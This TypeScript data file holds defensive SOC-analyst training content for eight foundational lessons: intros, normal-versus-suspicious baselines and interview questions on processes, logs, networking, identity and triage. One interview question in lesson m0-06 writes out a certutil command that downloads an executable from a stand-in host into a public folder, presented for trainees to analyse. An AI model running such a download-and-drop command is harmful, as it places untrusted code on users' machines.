// ============================================================
// BlueTeamDeck SOC Simulator — Academy M0 enrichment overlay (2026 upgrade)
// Per-lesson intro, prerequisites, baseline and interview for
// the eight IT & Computing Foundations lessons. Glossary term
// metadata rides on the lessons themselves (academy-types
// glossaryTerms) — see the level/glossary layer for rendering.
// All samples are SYNTHETIC TRAINING DATA. Public addresses use
// RFC 5737 documentation ranges; internal use RFC 1918 space.
// ============================================================

import type { TrackEnrichment } from './academy-enrich'

export const M0_ENRICH: TrackEnrichment = {

  'm0-01': {
    intro: 'This is the very first lesson of the entire Academy, and it exists because every later lesson quietly assumes you know what a computer is doing under the hood. When a detection says "process 4172 spawned by service X accessed the browser credential store", you need a mental picture of processes, services, RAM and storage for that sentence to mean anything. We start with the machine itself so that nothing in your future queue is magic.',
    prereqs: [],
    baseline: [
      { context: 'Process count on a healthy workstation', normal: '60–120 processes at idle, owned by the OS, signed vendors and the logged-in user', suspicious: 'A process whose name is a near-miss of a system binary (scvhost vs svchost), or executables running from user-writable folders', note: 'Count and ownership first, names and paths second — placement is evidence' },
      { context: 'CPU usage while "idle"', normal: 'Low single-digit percentages, brief spikes when apps update or index files', suspicious: 'Sustained near-100% with no user activity — could be cryptomining, a runaway job, or an indexing storm', note: 'Ask which process owns the load before calling it malicious — task manager / top gives you the owner' },
      { context: 'File writes', normal: 'Documents in user folders, caches in AppData, updates in vendor directories', suspicious: 'Executable or script files appearing in Temp, Downloads or document folders', note: 'Programs live in program locations; anything else is a placement question' },
    ],
    interview: [
      'Why does restarting a machine often "fix" problems, and when is restarting the wrong move in an investigation?',
      'Explain the difference between memory and storage to a non-technical executive in two sentences.',
      'What is a service, and why do attackers prize services for persistence?',
    ],
  },

  'm0-02': {
    intro: 'Windows event logs, Linux log files, scheduled tasks, services — the entire evidence base of SOC work is operating-system machinery. This lesson exists so that when you read "Event ID 4624, Logon Type 3" in week three, you already know what users, privileges and network logons are, and the log line is just new vocabulary for familiar machinery.',
    prereqs: ['m0-01'],
    baseline: [
      { context: 'Scheduled tasks on a healthy machine', normal: 'Vendor/OS-named tasks (Microsoft, Google, Adobe), running from signed paths in program folders', suspicious: 'A task created yesterday pointing into a user profile or Temp folder, or one whose name mimics an OS task', note: 'Creation time and target path decide; names are costume' },
      { context: 'Services', normal: 'Services whose binaries live in C:\\Windows\\System32 or vendor directories, running as documented accounts', suspicious: 'A new service whose executable path is under C:\\Users\\... or a world-writable folder', note: 'Service creation is rare and logged — treat every new one as worth ten seconds of path-checking' },
      { context: 'File tree placement', normal: 'System files in system folders, user files in user folders, programs in program folders', suspicious: 'Scripts or executables living beside documents, or in Temp/AppData execution paths', note: 'Read the full path aloud, segment by segment — misread paths misread cases' },
    ],
    interview: [
      'Walk me through what changes, security-wise, the moment an attacker goes from standard user to administrator on a machine.',
      'Why do attackers install services or scheduled tasks instead of just running their program again?',
      'Read this path aloud and tell me what you notice: C:\\Users\\Public\\svchost.exe',
    ],
  },

  'm0-03': {
    intro: 'Nearly every attack you will ever triage arrived over the web or through email — both of which are just the client-server conversation from this lesson. Phishing pages, malware downloads, command-and-control channels: all of them are HTTP(S) requests to a server somebody registered. This lesson gives you the five-step conversation so that "the endpoint connected to a six-day-old domain" reads as a story rather than a string of nouns.',
    prereqs: ['m0-01', 'm0-02'],
    baseline: [
      { context: 'DNS lookups from a workstation', normal: 'Well-known corporate and vendor domains, in bursts that track working hours', suspicious: 'Long random-looking subdomain strings (data encoded into lookups), or lookups of freshly registered domains', note: 'DNS is a diary — ask what the machine asked for, then ask who else asked for it' },
      { context: 'Web traffic timing', normal: 'Bursty, human-rhythm traffic during business hours; quiet overnight', suspicious: 'Metronome-regular contacts to one unfamiliar destination at all hours (beaconing)', note: 'Regularity is the tell — humans are messy, schedules are not' },
      { context: 'TLS padlock on a visited site', normal: 'Legitimate sites have valid certificates — and so do most phishing sites', suspicious: 'Certificate errors on a corporate internal site (should never happen) or users trained to ignore warnings', note: 'The padlock proves encryption, not identity; domain age is the phishing check that matters' },
    ],
    interview: [
      'What does the browser padlock prove, and what does it not prove?',
      'Walk me through what happens between typing a URL and seeing the page.',
      'Why do DNS logs appear in almost every network investigation?',
    ],
  },

  'm0-04': {
    intro: 'Connection tables, firewall logs, flow records — all of it is addresses, ports and protocols, the vocabulary of this lesson. When telemetry says "SMB connection to a workstation at 02:14", you need to hear "Windows file sharing, machine-to-machine, dead of night" and feel the questions that follow. This is the last foundations stop before the security-specific material begins.',
    prereqs: ['m0-03'],
    baseline: [
      { context: 'Outbound connections from a workstation', normal: 'A mix of corporate and vendor destinations on standard ports (443 dominant), following work hours', suspicious: 'One external address contacted on a fixed interval, or odd ports carrying steady traffic (non-443/80 to residential/cloud hosts)', note: 'Group by destination and interval — shape tells you more than any single row' },
      { context: 'Inbound connections to a workstation', normal: 'Management tooling from documented admin hosts', suspicious: 'Anything else — workstations rarely accept inbound SMB/RDP from peers; lateral movement looks exactly like this', note: 'Direction plus port: inbound 445/3389 from a peer is a high-value investigation starter' },
      { context: 'Scanning traffic', normal: 'Scheduled, documented vulnerability scans from the security team\'s address space', suspicious: 'Unsolicited sweeps from one source touching many hosts/ports rapidly', note: 'Check the scan calendar before alarming — context converts scary to scheduled' },
    ],
    interview: [
      'What is the difference between a switch and a router, and which one sees Internet-bound traffic?',
      'In a connection line, which side initiated: the one with port 52341 or the one with port 443?',
      'Describe beaconing in one sentence and say why regularity is the tell.',
    ],
  },

  'm0-05': {
    intro: 'Identity is the modern perimeter: most 2026 intrusions are stolen credentials and replayed sessions, not exploit code. This lesson exists so that when you meet "sign-in succeeded, MFA satisfied" in an investigation, you know exactly what was and was not proven — the distinction that separates an analyst from an alarm-raiser.',
    prereqs: ['m0-03'],
    baseline: [
      { context: 'Sign-in patterns for one user', normal: 'Consistent hours, locations, devices; failures are rare and isolated (typos)', suspicious: 'Success from a new country/ASN/device, or a burst of failures across many accounts followed by one success', note: 'Pattern over single events: one failure is a typo, five hundred is a spray' },
      { context: 'MFA prompts', normal: 'Prompted at new-device sign-ins, approved by the legitimate user who recognizes them', suspicious: 'Repeated denials then an approval at odd hours (MFA fatigue), or method changes shortly after help-desk contact', note: 'The approve/deny history is a mini-investigation of its own' },
      { context: 'Session lifetime', normal: 'Sessions end at logout or expiry; token use matches the device that earned it', suspicious: 'A valid session used from a different ASN/device/user-agent than where it was issued (replay geometry)', note: 'Revoke sessions before resetting passwords — the token survives the reset' },
    ],
    interview: [
      'What is the difference between authentication and authorization, with an example of each failing separately?',
      'Why does a password reset NOT evict an attacker who stole a session token?',
      'A sign-in succeeds with MFA satisfied from a country the user has never visited. What are your first three checks?',
    ],
  },

  'm0-06': {
    intro: 'Attackers type. The command line is where intrusions are driven — downloads, persistence, credential dumping, log clearing — and endpoint telemetry records those commands for you to read. This lesson makes the terminal a familiar place with safe, simple drills, so that a base64-encoded PowerShell line in week two is a puzzle to decode, not a wall of noise.',
    prereqs: ['m0-02'],
    baseline: [
      { context: 'PowerShell usage on a workstation', normal: 'Launched by admin tooling, software installers, or interactive users; short, readable command lines', suspicious: 'powershell.exe launched by Outlook/Word (Office should not script), -enc blobs, download-then-run one-liners', note: 'Parent process + switches first, decoded content second' },
      { context: 'Command origin', normal: 'Commands typed by a human or run from documented admin shares/tooling', suspicious: 'Script files (.ps1/.bat/.vbs) executing from Downloads, Temp, or AppData paths', note: 'Placement again: scripts are travelers, and travel leaves a path story' },
      { context: 'Administrative tools in use', normal: 'certutil, net, schtasks used by named admins during change windows', suspicious: 'The same binaries downloading files or creating tasks outside windows, from user workstations', note: 'Living-off-the-land is about context: right tool, wrong time, wrong machine' },
    ],
    interview: [
      'What does the -enc switch on a PowerShell command mean, and what is your safe next step?',
      'Why are scripts both an administrator\'s best friend and an attacker\'s favorite delivery format?',
      'Read me this line as a sentence — verb, adverbs, objects: certutil -urlcache -f http://x.example/a.exe C:\\Users\\Public\\a.exe',
    ],
  },

  'm0-07': {
    intro: 'Before the deep technical modules, you need the map: what threats, vulnerabilities, controls and risk actually mean, and the professional habits — verify claims, evidence before verdicts — that every later lesson assumes you hold. This is the shortest path to sounding (and thinking) like an analyst on day one.',
    prereqs: ['m0-01', 'm0-03', 'm0-05'],
    baseline: [
      { context: 'Risk conversation', normal: 'Threat, vulnerability, impact discussed with structure; controls proposed per weakness', suspicious: 'Risk reduced to a single "score" with no story, or fear-driven decisions with no threat model', note: 'The multiplication heuristic orders thinking; it is not a universal formula — formal methods exist' },
      { context: 'Response to an unusual finding', normal: 'Note the anomaly, hypothesize a benign explanation, look for confirming/killing evidence', suspicious: 'Instant verdicts in either direction — "definitely hacked" or "probably nothing" without checks', note: 'Unusual is a question, not an answer; the investigation is the answer' },
      { context: 'Control coverage', normal: 'Patch, MFA and backups present, layered with detective controls (the SOC)', suspicious: 'One perimeter firewall standing between everything and the Internet; "we have antivirus" as the entire program', note: 'Ask which attack classes the current controls actually defeat' },
    ],
    interview: [
      'Define threat, vulnerability and control, then use all three in one sentence about phishing.',
      'Why is "assume breach" a productive mindset even when nothing is on fire?',
      'What attack classes do patching, MFA and tested backups each defeat?',
    ],
  },

  'm0-08': {
    intro: 'This is the bridge into the rest of the course: the raw material of SOC work is events, alerts, IOCs and TTPs, and the job is turning claims into verdicts. Everything from Module 1 onward is ammunition for exactly this pipeline — so we name the pipeline first, read a real log line, and preview what your shift will actually feel like.',
    prereqs: ['m0-04', 'm0-05', 'm0-07'],
    baseline: [
      { context: 'Alert queue composition', normal: 'Mostly false positives and benign activity; a minority of true positives', suspicious: 'A sudden wall of identical criticals (new rule or campaign), or total silence (sensor outage)', note: 'Volume is a signal about the detection layer, not directly about attackers' },
      { context: 'IOC freshness', normal: 'Intel feeds refreshed on a schedule; stale indicators pruned', suspicious: 'Investigations built on months-old domains that now resolve to parked pages', note: 'IOCs age; always check the timestamp of the intelligence before hunting with it' },
      { context: 'Classification discipline', normal: 'Each closure names evidence, inference and unknowns separately', suspicious: 'Tickets closed with "user error" or "false positive" and no evidence trail', note: 'The verdict sentence is the product — audit your own closes' },
    ],
    interview: [
      'Walk me from event to incident — where does the human enter the pipeline and why?',
      'What is the difference between an IOC and a TTP, and which ages faster?',
      'What does a false positive actually tell you, and what should you do with that information?',
    ],
  },
}
